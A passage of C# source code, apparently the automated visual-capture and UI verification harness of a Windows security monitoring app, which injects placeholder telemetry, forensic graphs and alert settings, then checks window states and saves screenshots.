                            {
                                if (conns[ci].CountryCode == "US" || conns[ci].CountryCode == "CA" || pick == null)
                                {
                                    pick = conns[ci];
                                    if (conns[ci].CountryCode == "US") break;
                                }
                            }
                        }
                        if (pick != null)
                        {
                            hmGlobe.FocusOnCoordinates(pick.Longitude, pick.Latitude, 2.35);
                            hmGlobe.SelectConnectionForInspection(pick, false);
                        }
                    }
                }
                else if (step == 2)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "100-v655-world-globe-dns-hosted-city-state.png"));

                    // 2) Traffic Analysis Tiered Flow Map showing Website & Endpoint Cards with Hosted + Registered City/State
                    if (win.ForensicHeatmapsWorkspace != null && win.ForensicHeatmapsWorkspace.IsWorldHeatmapFullPage &&
                        win.ForensicHeatmapsWorkspace.WorldGlobeForVerify != null &&
                        win.ForensicHeatmapsWorkspace.WorldGlobeForVerify.OnToggleFullPageRequested != null)
                    {
                        win.ForensicHeatmapsWorkspace.WorldGlobeForVerify.OnToggleFullPageRequested();
                    }
                    win.SelectTab(5);
                    if (win.ForensicsSubTabButtons != null && win.ForensicsSubTabButtons.Length > 0 && win.ForensicsSubTabButtons[0] != null)
                    {
                        win.ForensicsSubTabButtons[0].RaiseEvent(new RoutedEventArgs(System.Windows.Controls.Primitives.ButtonBase.ClickEvent));
                    }
                    if (win.ForensicsWorkspace != null)
                    {
                        if (win.ForensicsWorkspace.IsRightDockVisible) win.ForensicsWorkspace.ToggleRightDock();

                        ProcessForensicReport dnsCityRep = new ProcessForensicReport
                        {
                            ProcessId = 4120,
                            ParentProcessId = 1440,
                            ParentProcessDisplay = "explorer.exe (PID 1440)",
                            ProcessName = "msedge.exe",
                            ProcessStatus = "Running",
                            ExecutablePath = @"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe",
                            ExecutableExists = true,
                            SignatureSummary = "Signed · Microsoft Corporation SHA-256 Verified"
                        };
                        dnsCityRep.GraphNodes.Add(new ForensicGraphNode { Id = "p_exp", Kind = "Ancestor", Tier = 0, Pid = 1440, Callout = "SOURCE / PARENT PROCESS (PPID)", Title = "explorer.exe (PID 1440)", Subtitle = "Signed · Microsoft Windows Shell", DetailLine1 = @"Exe: C:\Windows\explorer.exe" });
                        dnsCityRep.GraphNodes.Add(new ForensicGraphNode { Id = "t_edge", Kind = "Target", Tier = 1, Pid = 4120, Callout = "INVESTIGATED PROCESS", Title = "msedge.exe (PID 4120 · Running)", Subtitle = "Signed · Microsoft Corporation SHA-256 Verified", DetailLine1 = @"Exe: C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe" });
                        dnsCityRep.GraphNodes.Add(new ForensicGraphNode { Id = "w_cf", Kind = "Website", Tier = 3, Callout = "WEBSITE ACCESSED", Title = "dash.cloudflare.com", TargetDomain = "dash.cloudflare.com", TargetIp = "104.18.32.47", CountryCode = "CA", CountryName = "Canada" });
                        dnsCityRep.GraphNodes.Add(new ForensicGraphNode { Id = "w_gh", Kind = "Website", Tier = 3, Callout = "WEBSITE ACCESSED", Title = "github.com", TargetDomain = "github.com", TargetIp = "140.82.114.4", CountryCode = "US", CountryName = "United States" });
                        dnsCityRep.GraphNodes.Add(new ForensicGraphNode { Id = "w_de", Kind = "Website", Tier = 3, Callout = "WEBSITE ACCESSED", Title = "mirror.eu-cloud.de", TargetDomain = "mirror.eu-cloud.de", TargetIp = "151.101.1.69", CountryCode = "DE", CountryName = "Germany" });
                        dnsCityRep.GraphNodes.Add(new ForensicGraphNode { Id = "n_cf", Kind = "NetAllowed", Tier = 5, Callout = "ALLOWED DESTINATION", Title = "Endpoint: 104.18.32.47:443", Subtitle = "HTTPS TLS 1.3 · CDN Edge", TargetDomain = "dash.cloudflare.com", TargetIp = "104.18.32.47", CountryCode = "CA", CountryName = "Canada" });
                        dnsCityRep.GraphNodes.Add(new ForensicGraphNode { Id = "n_gh", Kind = "NetAllowed", Tier = 5, Callout = "ALLOWED DESTINATION", Title = "Endpoint: 140.82.114.4:443", Subtitle = "HTTPS TLS 1.3 · Direct Origin", TargetDomain = "github.com", TargetIp = "140.82.114.4", CountryCode = "US", CountryName = "United States" });
                        dnsCityRep.GraphNodes.Add(new ForensicGraphNode { Id = "n_de", Kind = "NetAllowed", Tier = 5, Callout = "LOGGED NON-FVEY DESTINATION", Title = "Endpoint: 151.101.1.69:443", Subtitle = "HTTPS TLS 1.3 · DE Mirror", TargetDomain = "mirror.eu-cloud.de", TargetIp = "151.101.1.69", CountryCode = "DE", CountryName = "Germany" });

                        dnsCityRep.GraphEdges.Add(new ForensicGraphEdge { FromId = "p_exp", ToId = "t_edge", Label = "SpawnedProcess", IsSpine = true });
                        dnsCityRep.GraphEdges.Add(new ForensicGraphEdge { FromId = "t_edge", ToId = "w_cf", Label = "HTTPS" });
                        dnsCityRep.GraphEdges.Add(new ForensicGraphEdge { FromId = "t_edge", ToId = "w_gh", Label = "HTTPS" });
                        dnsCityRep.GraphEdges.Add(new ForensicGraphEdge { FromId = "t_edge", ToId = "w_de", Label = "HTTPS" });
                        dnsCityRep.GraphEdges.Add(new ForensicGraphEdge { FromId = "w_cf", ToId = "n_cf", Label = "TLS 443" });
                        dnsCityRep.GraphEdges.Add(new ForensicGraphEdge { FromId = "w_gh", ToId = "n_gh", Label = "TLS 443" });
                        dnsCityRep.GraphEdges.Add(new ForensicGraphEdge { FromId = "w_de", ToId = "n_de", Label = "TLS 443" });

                        win.ForensicsWorkspace.ApplyReport(dnsCityRep);
                    }
                }
                else if (step == 3)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "101-v655-traffic-map-cards-dns-hosted-city-state.png"));
                    t.Stop();
                    win.ForceShutdownCleanly();
                }
            };
            t.Start();
        }

        private static void RunQuickV652VisualCapture(MainWidgetWindow win, string outDir)
        {
            DispatcherTimer t = new DispatcherTimer(DispatcherPriority.ApplicationIdle, win.Dispatcher);
            int step = 0;
            TelemetrySnapshot showcase = BuildNeutralVerificationSnapshot(win);
            List<ConnectionRecord> sampleLogs = BuildNeutralSearchRows(showcase);
            DateTime eLocal = new DateTime(2026, 12, 17, 18, 39, 40, DateTimeKind.Local);
            DateTime sLocal = eLocal.AddHours(-12);

            t.Interval = TimeSpan.FromMilliseconds(220);
            t.Tick += delegate
            {
                step++;
                if (step == 1)
                {
                    win.InjectVerificationSampleSnapshot(showcase);
                    win.SetLoggingShowcaseRows(sampleLogs, sLocal, eLocal, true);
                    if (win.MandatoryAuthOverlay != null)
                    {
                        win.MandatoryAuthOverlay.ConfigureShowcaseLoginAndRecoveryPreview();
                        win.MandatoryAuthOverlay.Visibility = Visibility.Visible;
                    }
                }
                else if (step == 2)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "87-v652-login-step1-no-mfa.png"));
                    if (win.MandatoryAuthOverlay != null)
                    {
                        win.MandatoryAuthOverlay.ConfigureShowcaseSecondStepMfaPreview();
                        win.MandatoryAuthOverlay.Visibility = Visibility.Visible;
                    }
                }
                else if (step == 3)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "88-v652-login-step2-separate-mfa-page.png"));
                    if (win.MandatoryAuthOverlay != null)
                    {
                        win.MandatoryAuthOverlay.ResetTransientMfaChallenges();
                        win.MandatoryAuthOverlay.Visibility = Visibility.Collapsed;
                    }
                    win.SelectTab(2); // Logging page with widened 154px From/To timestamp fields
                }
                else if (step == 4)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "89-v652-logging-widened-from-to.png"));
                    t.Stop();
                    win.ForceShutdownCleanly();
                }
            };
            t.Start();
        }

        private static void RunAutomatedVisualCapture(MainWidgetWindow win, string outDir)
        {
            DispatcherTimer stepTimer = new DispatcherTimer(DispatcherPriority.ApplicationIdle, win.Dispatcher);
            int step = 0;

            TelemetrySnapshot showcase = BuildNeutralVerificationSnapshot(win);
            List<ConnectionRecord> sampleLogs = BuildNeutralSearchRows(showcase);
            DateTime sLocal = DateTime.Today.AddHours(17);
            DateTime eLocal = DateTime.Today.AddHours(18);
            CertificateDetailsWindow certWin = null;
            QuickBlockDialog qbWin = null;
            AdminPasswordDialog authWin = null;
            VirusTotalWindow vtWin = null;
            LiveMapPopoutWindow popoutWin = null;
            double preCloseW = 0;
            double preCloseH = 0;

            stepTimer.Interval = TimeSpan.FromMilliseconds(240);
            stepTimer.Tick += delegate
            {
                step++;
                if (step == 1)
                {
                    win.InjectVerificationSampleSnapshot(showcase);
                    win.SetLoggingShowcaseRows(sampleLogs, sLocal, eLocal, true);
                    ForensicTransferQueryReport sampleTransfers = BuildSampleForensicTransferReport();
                    ForensicHeatmapReport sampleHeatmaps = ForensicHeatmapEngine.BuildFromRecords(
                        sampleTransfers,
                        showcase.ActiveConnections,
                        showcase.RecentBlockedEvents,
                        null,
                        showcase.Policy,
                        false);
                    win.InjectForensicHeatmapsShowcaseReport(sampleHeatmaps, true);
                    win.InjectExecutiveDashboardShowcaseData(showcase, sampleTransfers, sampleHeatmaps, BuildSampleV500ThreatVaultOverview(), true);
                    if (win.LlmWorkspace != null)
                    {
                        win.LlmWorkspace.ApplyOverviewReport(BuildSampleLlmOverviewReport());
                    }
                    preCloseW = win.Width;
                    preCloseH = win.Height;
                    win.MinimizeToAlwaysOnTopBanner();
                }
                else if (step == 2)
                {
                    if (!win.IsVisible || !win.Topmost || win.ShowInTaskbar)
                    {
                        throw new InvalidOperationException("Minimize-to-Banner mode must be visible, Always-on-Top (Topmost = true), and NOT in taskbar (ShowInTaskbar = false)!");
                    }
                    if (win.IsOutboundBlockFlashing || win.IsInboundBlockFlashing)
                    {
                        throw new InvalidOperationException("Calm minimized banner must not flash before new traffic is blocked!");
                    }
                    win.SaveRenderedPng(Path.Combine(outDir, "01-compact-securepc-banner.png"));

                    // Verify Outbound Blocked Traffic flashes Crimson Red when minimized
                    showcase.TotalBlockedOutbound = 10;
                    win.SimulateLiveSnapshotUpdateForVerification(showcase);
                    if (!win.IsOutboundBlockFlashing || win.IsInboundBlockFlashing)
                    {
                        throw new InvalidOperationException("Outbound blocked traffic while minimized must trigger Outbound Crimson flashing!");
                    }
                    string flashScratchDir = Environment.GetEnvironmentVariable("WINSECUREPC_FLASH_VERIFY_DIR");
                    if (!string.IsNullOrEmpty(flashScratchDir))
                    {
                        win.SaveRenderedPng(Path.Combine(flashScratchDir, "verify-flash-outbound-crimson.png"));
                    }

                    // Verify Inbound Blocked Traffic also triggers Inbound Amber flashing (dual alternating strobe when both active)
                    showcase.TotalBlockedInbound = 43;
                    win.SimulateLiveSnapshotUpdateForVerification(showcase);
                    if (!win.IsOutboundBlockFlashing || !win.IsInboundBlockFlashing)
                    {
                        throw new InvalidOperationException("Inbound blocked traffic while minimized must trigger Inbound Amber flashing!");
                    }
                    win.StepBannerFlashForVerification(); // phase 1 (gap)
                    win.StepBannerFlashForVerification(); // phase 2 (Amber lit)
                    if (!string.IsNullOrEmpty(flashScratchDir))
                    {
                        win.SaveRenderedPng(Path.Combine(flashScratchDir, "verify-flash-inbound-amber.png"));
                    }

                    // Restore baseline showcase counts
                    showcase.TotalBlockedOutbound = 9;
                    showcase.TotalBlockedInbound = 42;
                    win.SimulateLiveSnapshotUpdateForVerification(showcase);

                    // v5.4.0 Regression Gate: Capture Discord "dashboard" and "dashboard all" WHILE minimized to the ~680x42 Always-on-Top Banner!
                    // Both PNGs must render full-resolution non-black dashboards (zero black clipping) and leave Banner Mode intact.
                    byte[] bannerSinglePng = win.CaptureFullDashboardPngOnDispatcher("dashboard");
                    AssertNonBlackFullDashboardCapture(bannerSinglePng, 1600, 850, "Minimized-Banner single 'dashboard' capture");
                    File.WriteAllBytes(Path.Combine(outDir, "53-banner-minimized-discord-dashboard.png"), bannerSinglePng);

                    byte[] bannerAllPng = win.CaptureFullDashboardPngOnDispatcher("all");
                    AssertNonBlackFullDashboardCapture(bannerAllPng, 3200, 1750, "Minimized-Banner 4-screen 'dashboard all' capture");
                    File.WriteAllBytes(Path.Combine(outDir, "54-banner-minimized-discord-4screen-all.png"), bannerAllPng);

                    if (!win.IsVisible || !win.Topmost || win.ShowInTaskbar || win.Height > 80.0)
                    {
                        throw new InvalidOperationException("CaptureFullDashboardPngOnDispatcher while minimized to banner must restore compact Always-on-Top Banner Mode cleanly!");
                    }

                    // Also verify 'X' sends program to System Tray only (hidden from desktop & taskbar) and clears flash
                    win.HideToSystemTray();

                    byte[] traySinglePng = win.CaptureFullDashboardPngOnDispatcher("blocked");
                    AssertNonBlackFullDashboardCapture(traySinglePng, 1600, 850, "System-Tray-hidden 'dashboard blocked' capture");
                    if (win.IsVisible || win.ShowInTaskbar || win.IsOutboundBlockFlashing || win.IsInboundBlockFlashing)
                    {
                        throw new InvalidOperationException("Close ('X') must send program to System Tray only (hidden & ShowInTaskbar = false)!");
                    }

                    // Verify expanding back restores previous main window dimensions and ShowInTaskbar = true
                    win.InjectVerificationSampleSnapshot(showcase);
                    win.MinimizeToAlwaysOnTopBanner();
                    win.ExpandToMainWindow();
                    if (!win.IsVisible || win.Topmost || !win.ShowInTaskbar)
                    {
                        throw new InvalidOperationException("Expanded Main App Display must be visible with Topmost = false and ShowInTaskbar = true!");
                    }
                    if (Math.Abs(win.Width - preCloseW) > 2.0 || Math.Abs(win.Height - preCloseH) > 2.0)
                    {
                        throw new InvalidOperationException(string.Format(
                            "Restore failed to preserve previous window size: expected {0}x{1}, got {2}x{3}",
                            preCloseW, preCloseH, win.Width, win.Height));
                    }
                    win.SelectTab(0);
                }
                else if (step == 3)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "02-expanded-live-connections.png"));
                    win.SelectTab(1);
                }
                else if (step == 4)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "03-expanded-blocked.png"));
                    win.DrillDownFromKpiCard(2, "MONITOR");
                    win.SetLogPinShowcaseState(true, true);
                }
                else if (step == 5)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "04-logging-pinned-open.png"));
                    win.SetLogPinShowcaseState(false, false);
                }
                else if (step == 6)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "05-logging-unpinned-hidden.png"));
                    win.SetLogPinShowcaseState(true, true);
                    win.SelectTab(3);
                }
                else if (step == 7)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "06-expanded-fvey-region-policy.png"));
                    win.SelectTab(4);
                }
                else if (step == 8)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "07-expanded-allowlist-system.png"));
                    win.SelectTab(5);
                    win.InjectForensicShowcaseReport(BuildSampleForensicReport());
                }
                else if (step == 9)
                {
                    // Capture all 3 Network Traffic Analysis viewpoints (Tiered Flow, Waterfall, Orbiting),
                    // verify both Forensics graphs panels are collapsed by default, and verify zoomed-out Fit spreads without zooming back in!
                    if (!win.AreBothForensicsGraphsCollapsedByDefault())
                    {
                        throw new InvalidOperationException("Both Network Traffic Analysis and Local System Analysis must open with Graphs collapsed by default!");
                    }
                    win.SaveRenderedPng(Path.Combine(outDir, "11-expanded-forensics.png"));

                    win.VerifyAndApplyZoomOutFitSpreadShowcase();
                    win.SaveRenderedPng(Path.Combine(outDir, "29-forensics-zoomed-out-fit-spread.png"));
                    win.ResetForensicsMapShowcase();

                    win.SwitchForensicsViewpointShowcase(ForensicsWorkspaceControl.ViewWaterfall);
                    if (win.ForensicsActiveViewpoint != ForensicsWorkspaceControl.ViewWaterfall)
                    {
                        throw new InvalidOperationException("Traffic Analysis failed to switch to Waterfall viewpoint!");
                    }
                    win.SaveRenderedPng(Path.Combine(outDir, "24-forensics-waterfall.png"));

                    win.SwitchForensicsViewpointShowcase(ForensicsWorkspaceControl.ViewHostCoreOrbit);
                    if (win.ForensicsActiveViewpoint != ForensicsWorkspaceControl.ViewHostCoreOrbit)
                    {
                        throw new InvalidOperationException("Traffic Analysis failed to switch to Host Core Orbit viewpoint!");
                    }
                    win.SaveRenderedPng(Path.Combine(outDir, "25-forensics-host-core-orbit.png"));

                    // Collapse legs + resize card in Orbit, then verify Reset to Default restores Tiered Flow & expands all cards!
                    win.CollapseForensicGraphLegShowcase("reg_0");
                    win.ResizeForensicGraphCardShowcase("adframe_0", 470, 88);
                    win.ResetForensicsMapShowcase();
                    if (win.ForensicsActiveViewpoint != ForensicsWorkspaceControl.ViewTieredFlow)
                    {
                        throw new InvalidOperationException("Traffic Analysis Reset to Default failed to restore TieredFlow viewpoint!");
                    }

                    // Collapse unrelated legs (reg_0, web_1 -> net_1, child_0) into chrome.exe (+4 folded),
                    // resize adframe_0 card, and save the focused news-portal.example.com -> Ad Frame -> rtb-pixel.example.ru leg as a photo!
                    win.CollapseForensicGraphLegShowcase("reg_0");
                    win.CollapseForensicGraphLegShowcase("web_1");
                    win.CollapseForensicGraphLegShowcase("child_0");
                    win.ResizeForensicGraphCardShowcase("adframe_0", 470, 88);
                    win.SaveForensicFlowGraphPhotoShowcase(Path.Combine(outDir, "15-flowgraph-collapsed-leg-photo.png"));
                    win.SaveRenderedPng(Path.Combine(outDir, "16-forensics-collapsed-leg-view.png"));
                    // Reset back cleanly before testing popup
                    win.ResetForensicsMapShowcase();
                    win.OpenForensicNodePopupShowcase("adframe_0");
                }
                else if (step == 10)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "14-forensic-node-expanded-popup.png"));
                    win.CloseForensicNodePopupShowcase();
                    win.InjectForensicShowcaseReport(BuildSampleAllBrowsersForensicReport());
                    win.SaveRenderedPng(Path.Combine(outDir, "31-forensics-unified-all-browsers-map.png"));
                    win.InjectForensicShowcaseReport(BuildSampleForensicReport());
                    win.SelectTab(6);
                }
                else if (step == 11)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "12-expanded-about-crow.png"));
                    win.SelectTab(0);
                    certWin = win.OpenCertificateInspector(showcase.ActiveConnections[2], BuildSampleCertReport());
                }
                else if (step == 12)
                {
                    if (certWin != null)
                    {
                        certWin.SaveRenderedPng(Path.Combine(outDir, "08-openssl-certificate-inspector.png"));
                        certWin.Close();
                        certWin = null;
                    }
                    qbWin = new QuickBlockDialog(win, "203.0.113.0/24");
                    qbWin.Show();
                }
                else if (step == 13)
                {
                    if (qbWin != null)
                    {
                        qbWin.SaveRenderedPng(Path.Combine(outDir, "09-quick-block-dialog.png"));
                        qbWin.Close();
                        qbWin = null;
                    }
                    authWin = new AdminPasswordDialog(win, "Quick Block Cidr: 203.0.113.0/24", null);
                    authWin.SetNeutralShowcaseUsername("secops-admin");
                    authWin.Show();
                }
                else if (step == 14)
                {
                    if (authWin != null)
                    {
                        authWin.SaveRenderedPng(Path.Combine(outDir, "10-admin-password-dialog.png"));
                        authWin.Close();
                        authWin = null;
                    }
                    vtWin = win.OpenVirusTotalShowcase(BuildSampleVirusTotalReport());
                }
                else if (step == 15)
                {
                    if (vtWin != null)
                    {
                        vtWin.SaveRenderedPng(Path.Combine(outDir, "13-virustotal-results-window.png"));
                        vtWin.Close();
                        vtWin = null;
                    }
                    win.SelectTab(7);
                }
                else if (step == 16)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "17-expanded-local-lan.png"));
                    win.SelectTab(8);
                }
                else if (step == 17)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "18-expanded-ignored-noise.png"));
                    win.DrillDownFromKpiCard(1, "ALL");
                    if (win.ActiveTabIndex != 1) throw new InvalidOperationException("Red Blocked pill drill-down must open Blocked tab (1)!");
                    win.DrillDownFromKpiCard(2, "MONITOR");
                    if (win.ActiveTabIndex != 2) throw new InvalidOperationException("Yellow Logged pill drill-down must open Logging & Scanner tab (2)!");
                    win.DrillDownFromKpiCard(7, "ALL");
                    if (win.ActiveTabIndex != 7) throw new InvalidOperationException("Grey LAN pill drill-down must open Local Network tab (7)!");
                    win.DrillDownFromKpiCard(0, "ALL");
                    if (win.ActiveTabIndex != 0) throw new InvalidOperationException("Green Live pill drill-down must open Live Connections tab (0)!");
                    win.InjectAccessTopologyShowcaseReport(BuildSampleAccessTopologyReport());
                    win.SelectTab(9);
                }
                else if (step == 18)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "19-access-tiered-flow.png"));
                    win.SwitchAccessViewpointShowcase(AccessFlowWorkspaceControl.ViewWaterfall);
                }
                else if (step == 19)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "20-access-waterfall.png"));
                    win.SwitchAccessViewpointShowcase(AccessFlowWorkspaceControl.ViewHostCoreOrbit);
                }
                else if (step == 20)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "21-access-host-core-orbit.png"));
                    win.ResetAccessMapShowcase();
                    if (win.AccessActiveViewpoint != AccessFlowWorkspaceControl.ViewTieredFlow)
                    {
                        throw new InvalidOperationException("Access Logging Reset to Default failed to restore TieredFlow viewpoint!");
                    }
                    popoutWin = win.OpenAccessPopoutShowcase();
                }
                else if (step == 21)
                {
                    if (popoutWin == null || popoutWin.Owner != null || !popoutWin.ShowInTaskbar || !popoutWin.IsVisible || !popoutWin.IsFullscreen)
                    {
                        throw new InvalidOperationException("LiveMapPopoutWindow must open in Full Screen with Owner == null, ShowInTaskbar == true, and IsVisible == true!");
                    }
                    if (!win.VerifyAccessPopoutInteractiveUnlock())
                    {
                        throw new InvalidOperationException("Access Logging Full Screen map objects must be interactive and draggable (unlocked)!");
                    }
                    popoutWin.SaveRenderedPng(Path.Combine(outDir, "22-live-map-popout-window.png"));

                    // Verify minimizing MainWidgetWindow to Always-on-Top banner leaves modeless pop-out window visible!
                    win.MinimizeToAlwaysOnTopBanner();
                    if (!popoutWin.IsVisible)
                    {
                        throw new InvalidOperationException("Minimizing MainWidgetWindow to banner must NOT hide open LiveMapPopoutWindow!");
                    }
                    popoutWin.Close();
                    popoutWin = null;
                    win.ExpandToMainWindow();

                    // Also verify Traffic Analysis Full Screen pop-out opens in Full Screen with unlocked interactive cards!
                    LiveMapPopoutWindow fPop = win.OpenForensicsPopoutShowcase();
                    if (fPop == null || !fPop.IsFullscreen || !win.VerifyForensicsPopoutInteractiveUnlock())
                    {
                        throw new InvalidOperationException("Traffic Analysis Full Screen map objects must be interactive and draggable (unlocked)!");
                    }
                    fPop.Close();

                    win.InjectSettingsShowcaseReport(BuildSampleSoftwareLogsReport());
                    win.SelectTab(10);
                }
                else if (step == 22)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "23-expanded-settings-logs.png"));
                    if (win.SettingsWorkspace != null)
                    {
                        // 38: Neutral Showcase Embedded Local GGUF, 5-Layer Logic Gates & Official 3B-4B / 8B-9B <50% Provisioner
                        win.SettingsWorkspace.SwitchSubPage(1);
                        LlmSettingsConfig showcaseEmbCfg = new LlmSettingsConfig
                        {
                            ActivateLlm = true,
                            ConnectionType = "Embedded",
                            EmbeddedGgufModelPath = @"C:\WinSecurePC\data\models\Qwen3-4B-Q4_K_M.gguf",
                            EmbeddedLlamaServerExePath = @"C:\WinSecurePC\engine\llama\llama-server.exe",
                            EmbeddedGpuLayers = 99,
                            EmbeddedContextSize = 8192,
                            AutoDownload3B4BGguf = true,
                            AutoDownload8B9BGguf = false,
                            OverrideHardwareAndAdvisoryGate = false,
                            EnableBlueTeamLogicGates = true,
                            LogicGateAutoContainHighConfidence = true,
                            LogicGateSmart8020EscalationOnly = true,
                            AutoIntervalMinutes = 5,
                            AutoBlockMaliciousTraffic = true,
                            AutoStopKillMaliciousProcesses = false,
                            EnableMicrosoftCatalogHashChecks = true,
                            EnableVirusTotalVerification = true,
                            HasVirusTotalApiKey = true,
                            MaskedVirusTotalApiKey = "vt_••••••9f2a",
                            PreferredOperatingMode = "Auto"
                        };
                        win.SettingsWorkspace.ApplyLlmSettings(showcaseEmbCfg, new LlmStatusSummaryInfo
                        {
                            ActivateLlm = true,
                            OperatingMode = "Auto",
                            AutoIntervalMinutes = 5
                        });
                        win.SettingsWorkspace.UpdateOfficialModelProvisionVisual(new OfficialGgufProvisionStatus
                        {
                            HostHardwareSummary = "Baseline [MEASURED]: Idle 0.4% CPU · 312.0 MB RAM  ·  GPU: Dedicated GPU (16.0 GB free)  ·  RAM: 24.0 GB free  ·  Disk: 420.0 GB free",
                            BaselineStatus = "MEASURED",
                            BaselineSamplesCount = 6,
                            WinSecurePcIdleCpuPct = 0.4,
                            WinSecurePcIdleRamBytes = 312L * 1024L * 1024L,
                            Model3B4BInstalled = true,
                            Model3B4BPath = @"C:\WinSecurePC\data\models\Qwen3-4B-Q4_K_M.gguf",
                            Model8B9BInstalled = false,
                            Compat3B4B = new GgufHardwareCompatibilityVerdict
                            {
                                TierId = "3B-4B",
                                ModelFileName = "Qwen3-4B-Q4_K_M.gguf",
                                PhysicalDiskCanFit = true,
                                CompatibleUnder50Pct = true,
                                GpuOffloadRecommended = true,
                                EstimatedPeakImpactPct = 21.4,
                                ExecutionPathBadge = "GPU OFFLOAD (<50% VRAM)",
                                SummaryReason = "Compatible (<50% Impact): ~3.42 GiB VRAM footprint uses 21.4% of 16.0 GB GPU VRAM."
                            },
                            Compat8B9B = new GgufHardwareCompatibilityVerdict
                            {
                                TierId = "8B-9B",
                                ModelFileName = "Qwen3-8B-Q4_K_M.gguf",
                                PhysicalDiskCanFit = true,
                                CompatibleUnder50Pct = true,
                                GpuOffloadRecommended = true,
                                EstimatedPeakImpactPct = 40.3,
                                ExecutionPathBadge = "GPU OFFLOAD (<50% VRAM)",
                                SummaryReason = "Compatible (<50% Impact): ~6.45 GiB VRAM footprint uses 40.3% of 16.0 GB GPU VRAM."
                            },
                            State = "READY",
                            ProgressPct = 100.0,
                            DetailMessage = "Verified & staged Qwen3-4B-Q4_K_M.gguf (SHA-256 LFS match · gguf-recon CLEAN · 21% GPU impact)."
                        });
                        win.SettingsWorkspace.UpdateLogicGatesVisual(new LogicGateSweepReport
                        {
                            DurationMs = 3.8,
                            ActorsEvaluated = 18,
                            FastPathCleanCount = 17,
                            EscalatedActorsCount = 1,
                            AutoContainedCount = 0,
                            OverallThreatLevel = "CLEAN"
                        });
                        win.SettingsWorkspace.UpdateEmbeddedLlamaInstallVisual(new GgufModelRuntimeStatus
                        {
                            EmbeddedModeSelected = true,
                            LlamaServerInstalled = true,
                            LlamaServerExePath = @"C:\WinSecurePC\engine\llama\llama-server.exe",
                            InstallState = "INSTALLED",
                            InstalledReleaseTag = "b13171",
                            InstallDetail = "Installed official llama.cpp b13171 (Vulkan GPU x64 · SHA-256 verified) — isolated outside Admin/SYSTEM.",
                            ScanVerdict = "CLEAN",
                            ScanSummary = "CLEAN (GGUF v3 · 289 tensors in-bounds · 0 EOF slack bytes · All split shards read-locked · Canonical template verified)"
                        });
                        win.SettingsWorkspace.ApplyGgufScanReport(new GgufReconScanReport
                        {
                            Verdict = "CLEAN",
                            SafeToLoad = true,
                            Summary = "CLEAN (GGUF v3 · 289 tensors in-bounds · 0 EOF slack bytes · All split shards read-locked · Canonical template verified)"
                        });
                        win.SaveRenderedPng(Path.Combine(outDir, "38-settings-llm-gguf-sandbox.png"));

                        // 40: Neutral Showcase Local LLM + Optional Dynamic Managed SSH Tunnel Keepalive & TLS Pin
                        LlmSettingsConfig demoTunnelCfg = new LlmSettingsConfig
                        {
                            ActivateLlm = true,
                            ConnectionType = "Local",
                            LocalBaseUrl = "http://127.0.0.1",
                            LocalPort = 11434,
                            LocalModelName = "llama3.1:8b",
                            AutoDownload3B4BGguf = true,
                            AutoDownload8B9BGguf = true,
                            EnableBlueTeamLogicGates = true,
                            LogicGateAutoContainHighConfidence = true,
                            LogicGateSmart8020EscalationOnly = true,
                            EnableManagedSshTunnel = true,
                            SshTunnelHost = "198.51.100.25",
                            SshTunnelPort = 22,
                            SshTunnelUser = "secops"
                        };
                        win.SettingsWorkspace.ApplyLlmSettings(demoTunnelCfg, new LlmStatusSummaryInfo
                        {
                            ActivateLlm = true,
                            OperatingMode = "Auto",
                            AutoIntervalMinutes = 5
                        });
                        win.SaveRenderedPng(Path.Combine(outDir, "40-settings-llm-ssh-tunnel.png"));

                        // 39: Neutral Showcase Encrypted Gmail, SMS/Voice Tripwire, Private Discord Bot + Webcam Switch & PQC OS DB
                        win.SettingsWorkspace.SwitchSubPage(2);
                        CommsAndAlertsConfig showcaseComms = new CommsAndAlertsConfig
                        {
                            EnablePublicPortTripwire = true,
                            AlertCooldownMinutes = 5,
                            EnableGmailAlerts = true,
                            GmailSenderAddress = "secops.alerts@example.com",
                            GmailRecipientAddresses = "soc-oncall@example.com",
                            GmailSmtpHost = "smtp.gmail.com",
                            GmailSmtpPort = 587,
                            HasGmailAppTokenId = true,
                            PhoneAlertMode = "SmsAndVoiceCall",
                            TelephonyProvider = "Twilio",
                            TelephonyAccountId = "AC00000000000000000000000000000000",
                            HasTelephonyAuthToken = true,
                            OutboundFromOrGoogleVoiceCallerId = "+12025550140",
                            PresetPhoneCallAndSmsList = "+12025550191, +12025550192",
                            EnableDiscordBot = true,
                            HasDiscordBotToken = true,
                            DiscordPrivateChannelId = "1200000000000000001",
                            AllowedDiscordUserIds = "1100000000000000001",
                            ForwardEmergencyAlertsToDiscord = true,
                            EnableDiscordWebcamCapture = false,
                            WebcamWatchIntervalSeconds = 30,
                            WebcamWatchDurationMinutes = 5,
                            EnableScreenLockNotifications = true,
                            EnablePowerStatusNotifications = true
                        };
                        win.SettingsWorkspace.ApplyCommsAndAlertsStatus(new CommsAndAlertsStatusSummary
                        {
                            Config = showcaseComms,
                            DiscordBotState = "CONNECTED",
                            DiscordBotDetail = "Listening on private channel 1200000000000000001 (TLS 1.3 · dashboard, all, desktop, webcam watch, power, lock ready).",
                            DiscordMessagesHandled = 12,
                            TripwireBlocksCount = 1,
                            EmergencyAlertsSent = 1,
                            LastAlertSummary = "Contained outbound TCP/22 -> 203.0.113.88 (TLS Email + Discord PNG delivered).",
                            HostScreenPowerSummary = "Screen: UNLOCKED · Plugged In (AC Power) · 96%",
                            WebcamWatchActive = false,
                            WebcamWatchSummary = "Webcam Watch: Inactive",
